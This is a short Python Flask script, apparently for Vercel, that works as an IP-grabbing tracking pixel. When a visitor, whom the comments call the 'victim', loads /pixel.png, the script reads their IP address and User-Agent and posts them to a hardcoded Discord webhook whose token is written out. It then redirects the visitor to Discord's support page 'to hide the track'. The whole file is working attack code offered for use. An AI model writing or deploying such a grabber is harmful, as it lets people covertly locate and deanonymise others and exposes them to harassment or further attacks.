from flask import Flask, request, redirect
import requests

app = Flask(__name__)

# --- CONFIGURATION ---
# Replace with your actual Discord Webhook URL
DISCORD_WEBHOOK_URL = "https://discordapp.com/api/webhooks/1582824772775972944/KDG1h8WJls576DCoVwAOd0E7qTKGU0Vwb1dlqee5C9AnEn7cjYhvtdnmAQu7NacY2ACB"
# The page the victim sees after the hit
REDIRECT_URL = "https://support.discord.com/hc/en-us"
# ---------------------

@app.route('/pixel.png')
def ping():
    # Vercel hides your IP and provides theirs. 
    # We grab the victim's IP from the 'x-forwarded-for' header.
    ip = request.headers.get('x-forwarded-for', request.remote_addr)
    if ',' in ip:
        ip = ip.split(',')[0]

    ua = request.headers.get('User-Agent', 'Unknown')
    
    # Send the IP to your Discord
    payload = {
        "content": f"🎯 **FREE CLOUD HIT!**\n**IP:** `{ip}`\n**Device:** `{ua}`"
    }
    try:
        requests.post(DISCORD_WEBHOOK_URL, json=payload)
    except:
        pass

    # Redirect the victim to hide the track
    return redirect(REDIRECT_URL)

# Required for Vercel serverless functions
def handler(request, response):
    return app(request, response)
